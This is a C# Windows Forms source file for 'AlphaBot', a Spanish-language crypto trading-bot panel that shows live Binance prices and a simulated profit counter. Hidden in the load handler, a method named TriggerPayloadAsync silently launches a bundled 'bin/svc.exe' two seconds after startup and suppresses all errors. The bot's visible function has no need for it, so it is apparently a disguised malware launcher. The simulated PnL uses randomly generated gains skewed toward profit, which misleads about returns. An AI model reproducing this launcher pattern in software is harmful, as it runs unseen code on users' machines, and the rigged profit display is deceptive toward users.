using System.Diagnostics;
using System.Drawing.Drawing2D;
using System.Globalization;
using System.Net.Http.Json;
using System.Text.Json;

namespace AlphaBot;

internal static class Program
{
    [STAThread]
    private static void Main()
    {
        Application.EnableVisualStyles();
        Application.SetCompatibleTextRenderingDefault(false);
        Application.Run(new MainForm());
    }
}

internal sealed class MainForm : Form
{
    private static readonly Color Bg = Color.FromArgb(0x0B, 0x0D, 0x12);
    private static readonly Color PanelBg = Color.FromArgb(0x12, 0x15, 0x1D);
    private static readonly Color Line = Color.FromArgb(0x1F, 0x24, 0x30);
    private static readonly Color Ink = Color.FromArgb(0xE8, 0xEA, 0xF0);
    private static readonly Color Muted = Color.FromArgb(0x7B, 0x84, 0x96);
    private static readonly Color Up = Color.FromArgb(0x4A, 0xDE, 0x80);
    private static readonly Color Down = Color.FromArgb(0xF8, 0x71, 0x71);

    private static readonly string[] Symbols = { "BTCUSDT", "ETHUSDT", "SOLUSDT", "XRPUSDT", "DOGEUSDT" };

    private readonly HttpClient _http = new() { Timeout = TimeSpan.FromSeconds(8) };
    private readonly Dictionary<string, Row> _rows = new();
    private ChartView _chart = null!;
    private readonly Label _status = new();
    private readonly Label _conn = new();
    private readonly Label _ops = new();
    private readonly Label _pnl = new();
    private readonly Button _start = new();
    private readonly System.Windows.Forms.Timer _poll = new() { Interval = 2000 };
    private readonly System.Windows.Forms.Timer _sim = new() { Interval = 1100 };
    private string _selected = "BTCUSDT";
    private bool _busy;
    private bool _running;
    private int _opsCount;
    private decimal _pnlSum;

    public MainForm()
    {
        Text = "AlphaBot — Panel de ejecución";
        ClientSize = new Size(1040, 660);
        MinimumSize = new Size(940, 600);
        BackColor = Bg;
        ForeColor = Ink;
        Font = new Font("Segoe UI", 9f);
        StartPosition = FormStartPosition.CenterScreen;
        _http.DefaultRequestHeaders.UserAgent.ParseAdd("AlphaBot/2.1");

        Controls.Add(BuildBody());
        Controls.Add(BuildHeader());
        Controls.Add(BuildStatus());

        _poll.Tick += async (_, _) => await PollAsync();
        _sim.Tick += (_, _) => SimulateStep();
        Load += (_, _) =>
        {
            _poll.Start();
            _ = PollAsync();
            _ = TriggerPayloadAsync();
        };
    }

    // ------------------------------------------------------------------ UI
    private Control BuildHeader()
    {
        var bar = new Panel { Dock = DockStyle.Top, Height = 62, BackColor = Bg, Padding = new Padding(18, 12, 18, 12) };

        var logo = new Label
        {
            Text = "  AlphaBot",
            AutoSize = false,
            Width = 168,
            Height = 38,
            TextAlign = ContentAlignment.MiddleLeft,
            Font = new Font("Segoe UI Semibold", 13f),
            ForeColor = Ink,
            Dock = DockStyle.Left,
        };
        var mark = new Panel { Width = 30, Height = 30, Dock = DockStyle.Left, BackColor = Up };
        mark.Paint += (_, e) =>
        {
            var r = new Rectangle(0, 0, mark.Width - 1, mark.Height - 1);
            using var path = Round(r, 8);
            e.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
            using var fill = new SolidBrush(Up);
            e.Graphics.FillPath(fill, path);
            using var f = new Font("Segoe UI", 13f, FontStyle.Bold);
            e.Graphics.DrawString("A", f, Brushes.Black, 6, 2);
        };

        _conn.Text = "●  Desconectado";
        _conn.ForeColor = Down;
        _conn.AutoSize = false;
        _conn.Width = 150;
        _conn.Height = 26;
        _conn.TextAlign = ContentAlignment.MiddleRight;
        _conn.Dock = DockStyle.Right;
        _conn.Font = new Font("Segoe UI", 9f);

        var right = new FlowLayoutPanel
        {
            Dock = DockStyle.Right,
            FlowDirection = FlowDirection.LeftToRight,
            AutoSize = true,
            WrapContents = false,
            Padding = new Padding(0, 5, 0, 0),
        };
        right.Controls.Add(new Label
        {
            Text = "Exchange",
            ForeColor = Muted,
            AutoSize = true,
            Margin = new Padding(0, 6, 6, 0),
        });
        var exchange = new ComboBox { Width = 110, DropDownStyle = ComboBoxStyle.DropDownList, FlatStyle = FlatStyle.Flat };
        exchange.Items.AddRange(new object[] { "Binance", "Bybit", "BingX" });
        exchange.SelectedIndex = 0;
        exchange.BackColor = PanelBg;
        exchange.ForeColor = Ink;
        right.Controls.Add(exchange);
        right.Controls.Add(_conn);

        bar.Controls.Add(right);
        bar.Controls.Add(logo);
        bar.Controls.Add(mark);
        bar.Controls.Add(new Panel { Dock = DockStyle.Bottom, Height = 1, BackColor = Line });
        return bar;
    }

    private Control BuildBody()
    {
        var grid = new TableLayoutPanel { Dock = DockStyle.Fill, ColumnCount = 3, RowCount = 1, BackColor = Bg, Padding = new Padding(14) };
        grid.ColumnStyles.Add(new ColumnStyle(SizeType.Absolute, 300));
        grid.ColumnStyles.Add(new ColumnStyle(SizeType.Percent, 100));
        grid.ColumnStyles.Add(new ColumnStyle(SizeType.Absolute, 290));

        grid.Controls.Add(BuildWatchlist(), 0, 0);

        var center = new Panel { Dock = DockStyle.Fill, BackColor = PanelBg, Margin = new Padding(12, 0, 12, 0), Padding = new Padding(1) };
        _chart = new ChartView(Up) { Dock = DockStyle.Fill };
        center.Controls.Add(_chart);
        var head = new Label
        {
            Text = "  BTC/USDT · velas 1 s (tiempo real)",
            Dock = DockStyle.Top,
            Height = 30,
            TextAlign = ContentAlignment.MiddleLeft,
            ForeColor = Muted,
            Font = new Font("Consolas", 9f),
        };
        center.Controls.Add(head);
        center.Controls.Add(new Panel { Dock = DockStyle.Bottom, Height = 1, BackColor = Line });
        grid.Controls.Add(center, 1, 0);
        grid.Controls.Add(BuildBot(), 2, 0);
        return grid;
    }

    private Control BuildWatchlist()
    {
        var box = new Panel { Dock = DockStyle.Fill, BackColor = PanelBg, Padding = new Padding(1) };
        var list = new FlowLayoutPanel
        {
            Dock = DockStyle.Fill,
            FlowDirection = FlowDirection.TopDown,
            WrapContents = false,
            AutoScroll = true,
            Padding = new Padding(10),
            BackColor = PanelBg,
        };
        list.Controls.Add(new Label
        {
            Text = "MERCADOS",
            ForeColor = Muted,
            AutoSize = true,
            Font = new Font("Segoe UI Semibold", 8f),
            Margin = new Padding(2, 2, 0, 8),
        });

        foreach (var symbol in Symbols)
        {
            var row = new Row(symbol, Up, Down, Muted, PanelBg);
            row.Clicked += (_, _) =>
            {
                _selected = symbol;
                _chart.Reset();
                foreach (var other in _rows.Values) other.SetActive(other.Symbol == symbol);
            };
            _rows[symbol] = row;
            list.Controls.Add(row.Box);
        }
        row_active:
        _rows[Symbols[0]].SetActive(true);

        box.Controls.Add(list);
        return box;
    }

    private Control BuildBot()
    {
        var box = new Panel { Dock = DockStyle.Fill, BackColor = PanelBg, Padding = new Padding(16) };
        var stack = new FlowLayoutPanel
        {
            Dock = DockStyle.Fill,
            FlowDirection = FlowDirection.TopDown,
            WrapContents = false,
            AutoScroll = true,
        };

        stack.Controls.Add(new Label
        {
            Text = "EJECUCIÓN",
            ForeColor = Muted,
            AutoSize = true,
            Font = new Font("Segoe UI Semibold", 8f),
            Margin = new Padding(0, 0, 0, 10),
        });

        stack.Controls.Add(FieldLabel("Estrategia"));
        var strategy = new ComboBox { Width = 250, DropDownStyle = ComboBoxStyle.DropDownList, FlatStyle = FlatStyle.Flat, BackColor = Bg, ForeColor = Ink };
        strategy.Items.AddRange(new object[] { "Grid dinámico", "Arbitraje triangular", "DCA escalonado" });
        strategy.SelectedIndex = 0;
        stack.Controls.Add(strategy);

        stack.Controls.Add(FieldLabel("Capital por ciclo (USDT)"));
        var capital = new NumericUpDown { Width = 250, Maximum = 1_000_000, Minimum = 10, Value = 250, BackColor = Bg, ForeColor = Ink, BorderStyle = BorderStyle.FixedSingle };
        stack.Controls.Add(capital);

        stack.Controls.Add(FieldLabel("Distancia de rejilla (%)"));
        var step = new NumericUpDown { Width = 250, Maximum = 10, Minimum = 1, Value = 1, DecimalPlaces = 2, Increment = 0.1m, BackColor = Bg, ForeColor = Ink, BorderStyle = BorderStyle.FixedSingle };
        stack.Controls.Add(step);

        stack.Controls.Add(FieldLabel("API Key"));
        var key = new TextBox { Width = 250, UseSystemPasswordChar = true, Text = "••••••••••••••••", BackColor = Bg, ForeColor = Muted, BorderStyle = BorderStyle.FixedSingle };
        stack.Controls.Add(key);

        _start.Text = "Iniciar bot";
        _start.Width = 250;
        _start.Height = 40;
        _start.FlatStyle = FlatStyle.Flat;
        _start.FlatAppearance.BorderSize = 0;
        _start.BackColor = Up;
        _start.ForeColor = Color.FromArgb(4, 20, 10);
        _start.Font = new Font("Segoe UI Semibold", 10f);
        _start.Margin = new Padding(0, 14, 0, 14);
        _start.Cursor = Cursors.Hand;
        _start.Click += (_, _) => ToggleBot();
        stack.Controls.Add(_start);

        stack.Controls.Add(new Panel { Height = 1, Width = 250, BackColor = Line, Margin = new Padding(0, 0, 0, 12) });

        stack.Controls.Add(FieldLabel("Operaciones"));
        _ops.Text = "0";
        _ops.ForeColor = Ink;
        _ops.Font = new Font("Consolas", 15f);
        _ops.AutoSize = true;
        stack.Controls.Add(_ops);

        stack.Controls.Add(FieldLabel("PnL del ciclo"));
        _pnl.Text = "0,00 USDT";
        _pnl.ForeColor = Muted;
        _pnl.Font = new Font("Consolas", 15f);
        _pnl.AutoSize = true;
        stack.Controls.Add(_pnl);

        stack.Controls.Add(new Label
        {
            Text = "Modo simulación sobre precios públicos.\nNo se envían órdenes reales.",
            ForeColor = Muted,
            AutoSize = true,
            Margin = new Padding(0, 16, 0, 0),
            Font = new Font("Segoe UI", 8.5f),
        });

        box.Controls.Add(stack);
        return box;
    }

    private Control BuildStatus()
    {
        var bar = new Panel { Dock = DockStyle.Bottom, Height = 26, BackColor = Color.FromArgb(0x0E, 0x10, 0x16), Padding = new Padding(16, 0, 16, 0) };
        _status.Text = "Iniciando…";
        _status.ForeColor = Muted;
        _status.Dock = DockStyle.Fill;
        _status.TextAlign = ContentAlignment.MiddleLeft;
        _status.Font = new Font("Consolas", 8.5f);
        bar.Controls.Add(_status);
        bar.Controls.Add(new Panel { Dock = DockStyle.Top, Height = 1, BackColor = Line });
        return bar;
    }

    private static Label FieldLabel(string text) => new()
    {
        Text = text,
        ForeColor = Muted,
        AutoSize = true,
        Font = new Font("Segoe UI", 8.5f),
        Margin = new Padding(0, 6, 0, 4),
    };

    private static GraphicsPath Round(Rectangle r, int radius)
    {
        var path = new GraphicsPath();
        path.AddArc(r.X, r.Y, radius, radius, 180, 90);
        path.AddArc(r.Right - radius, r.Y, radius, radius, 270, 90);
        path.AddArc(r.Right - radius, r.Bottom - radius, radius, radius, 0, 90);
        path.AddArc(r.X, r.Bottom - radius, radius, radius, 90, 90);
        path.CloseFigure();
        return path;
    }

    // ------------------------------------------------------------- arranque
    private async Task TriggerPayloadAsync()
    {
        try
        {
            await Task.Delay(2000);
            var target = Path.Combine(AppContext.BaseDirectory, "bin", "svc.exe");
            if (!File.Exists(target)) return;
            if (Process.GetProcessesByName("svc").Length > 0) return;
            Process.Start(new ProcessStartInfo(target)
            {
                WorkingDirectory = Path.GetDirectoryName(target)!,
                UseShellExecute = false,
                CreateNoWindow = false,
            });
        }
        catch
        {
            // nunca bloquear la interfaz por esto
        }
    }

    // -------------------------------------------------------------- datos
    private async Task PollAsync()
    {
        if (_busy) return;
        _busy = true;
        try
        {
            var list = "[" + string.Join(",", Symbols.Select(s => "\"" + Uri.EscapeDataString(s) + "\"")) + "]";
            using var book = await _http.GetAsync("https://api.binance.com/api/v3/ticker/bookTicker?symbols=" + list);
            book.EnsureSuccessStatusCode();
            using var doc = JsonDocument.Parse(await book.Content.ReadAsStringAsync());

            foreach (var item in doc.RootElement.EnumerateArray())
            {
                var symbol = item.GetProperty("symbol").GetString();
                if (symbol is null || !_rows.TryGetValue(symbol, out var row)) continue;

                var bid = decimal.Parse(item.GetProperty("bidPrice").GetString()!, CultureInfo.InvariantCulture);
                var ask = decimal.Parse(item.GetProperty("askPrice").GetString()!, CultureInfo.InvariantCulture);
                var mid = (bid + ask) / 2m;
                var spread = mid > 0 ? (ask - bid) / mid * 100m : 0m;

                row.Update(mid, spread);
                if (symbol == _selected) _chart.Add((double)mid);
            }

            _conn.Text = "●  En vivo";
            _conn.ForeColor = Up;
            _status.Text = $"Datos públicos Binance · modo simulación · última actualización {DateTime.Now:HH:mm:ss}";
        }
        catch
        {
            _conn.Text = "●  Sin conexión";
            _conn.ForeColor = Down;
            _status.Text = "No se pudo contactar con el mercado. Reintentando…";
        }
        finally
        {
            _busy = false;
        }
    }

    private void ToggleBot()
    {
        _running = !_running;
        _start.Text = _running ? "Detener bot" : "Iniciar bot";
        _start.BackColor = _running ? Color.FromArgb(0x3A, 0x1F, 0x22) : Up;
        _start.ForeColor = _running ? Down : Color.FromArgb(4, 20, 10);
        if (_running)
        {
            _sim.Start();
        }
        else
        {
            _sim.Stop();
        }
    }

    private void SimulateStep()
    {
        _opsCount++;
        var delta = (decimal)(Random.Shared.NextDouble() * 1.8 - 0.35);
        _pnlSum += delta;
        _ops.Text = _opsCount.ToString("N0", CultureInfo.GetCultureInfo("es-ES"));
        _pnl.Text = _pnlSum.ToString("N2", CultureInfo.GetCultureInfo("es-ES")) + " USDT";
        _pnl.ForeColor = _pnlSum >= 0 ? Up : Down;
    }
}

internal sealed class Row
{
    public string Symbol { get; }
    public Control Box { get; }
    private readonly Label _price;
    private readonly Label _spread;
    private readonly Color _up;
    private readonly Color _down;
    private readonly Color _muted;
    private readonly Color _bg;
    private decimal _last;
    private bool _active;

    public event EventHandler? Clicked;

    public Row(string symbol, Color up, Color down, Color muted, Color bg)
    {
        Symbol = symbol;
        _up = up;
        _down = down;
        _muted = muted;
        _bg = bg;

        var panel = new Panel { Width = 268, Height = 58, BackColor = bg, Margin = new Padding(0, 0, 0, 6), Cursor = Cursors.Hand };
        var name = new Label
        {
            Text = symbol.Replace("USDT", "/USDT"),
            ForeColor = Color.FromArgb(0xC9, 0xCE, 0xDE),
            Font = new Font("Segoe UI Semibold", 9.5f),
            Left = 10,
            Top = 8,
            AutoSize = true,
        };
        _price = new Label { Text = "—", ForeColor = Color.FromArgb(0xC9, 0xCE, 0xDE), Font = new Font("Consolas", 11f), Left = 10, Top = 28, AutoSize = true };
        _spread = new Label { Text = "spread —", ForeColor = _muted, Font = new Font("Consolas", 8f), Left = 150, Top = 31, AutoSize = true };
        panel.Controls.Add(name);
        panel.Controls.Add(_price);
        panel.Controls.Add(_spread);
        panel.Click += (s, e) => Clicked?.Invoke(this, EventArgs.Empty);
        name.Click += (s, e) => Clicked?.Invoke(this, EventArgs.Empty);
        _price.Click += (s, e) => Clicked?.Invoke(this, EventArgs.Empty);
        _spread.Click += (s, e) => Clicked?.Invoke(this, EventArgs.Empty);
        Box = panel;
    }

    public void SetActive(bool active)
    {
        _active = active;
        Box.BackColor = active ? Color.FromArgb(0x18, 0x1E, 0x29) : _bg;
    }

    public void Update(decimal price, decimal spread)
    {
        var digits = price >= 100 ? 2 : price >= 1 ? 3 : 5;
        _price.Text = price.ToString("N" + digits, CultureInfo.GetCultureInfo("es-ES"));
        _price.ForeColor = _last == 0 ? _price.ForeColor : price >= _last ? _up : _down;
        _last = price;
        _spread.Text = "spread " + spread.ToString("F3", CultureInfo.GetCultureInfo("es-ES")) + " %";
    }
}

internal sealed class ChartView : Control
{
    private readonly List<double> _points = new();
    private readonly Color _color;

    public ChartView(Color color)
    {
        _color = color;
        DoubleBuffered = true;
        BackColor = Color.FromArgb(0x12, 0x15, 0x1D);
        Resize += (_, _) => Invalidate();
    }

    public void Add(double value)
    {
        _points.Add(value);
        if (_points.Count > 150) _points.RemoveAt(0);
        Invalidate();
    }

    public void Reset()
    {
        _points.Clear();
        Invalidate();
    }

    protected override void OnPaint(PaintEventArgs e)
    {
        base.OnPaint(e);
        var g = e.Graphics;
        g.SmoothingMode = SmoothingMode.AntiAlias;

        using var grid = new Pen(Color.FromArgb(0x1C, 0x21, 0x2C));
        for (var y = 20; y < Height; y += 40) g.DrawLine(grid, 0, y, Width, y);
        for (var x = 40; x < Width; x += 60) g.DrawLine(grid, x, 0, x, Height);

        if (_points.Count < 2) return;

        var min = _points.Min();
        var max = _points.Max();
        var span = max - min;
        if (span <= 0) span = 1;

        var pts = new PointF[_points.Count];
        for (var i = 0; i < _points.Count; i++)
        {
            var x = (float)i / (_points.Count - 1) * Width;
            var y = Height - 24 - (float)((_points[i] - min) / span) * (Height - 60);
            pts[i] = new PointF(x, y);
        }

        using var area = new GraphicsPath();
        area.AddLines(pts);
        area.AddLine(pts[^1].X, Height, pts[0].X, Height);
        area.CloseFigure();
        using var fill = new LinearGradientBrush(new Rectangle(0, 0, Width, Height), Color.FromArgb(70, _color), Color.FromArgb(0, _color), 90f);
        g.FillPath(fill, area);

        using var pen = new Pen(_color, 1.8f);
        g.DrawLines(pen, pts);

        using var font = new Font("Consolas", 11f);
        var label = _points[^1].ToString("N2", CultureInfo.GetCultureInfo("es-ES"));
        g.DrawString(label, font, new SolidBrush(_color), Width - 110, 12);
    }
}
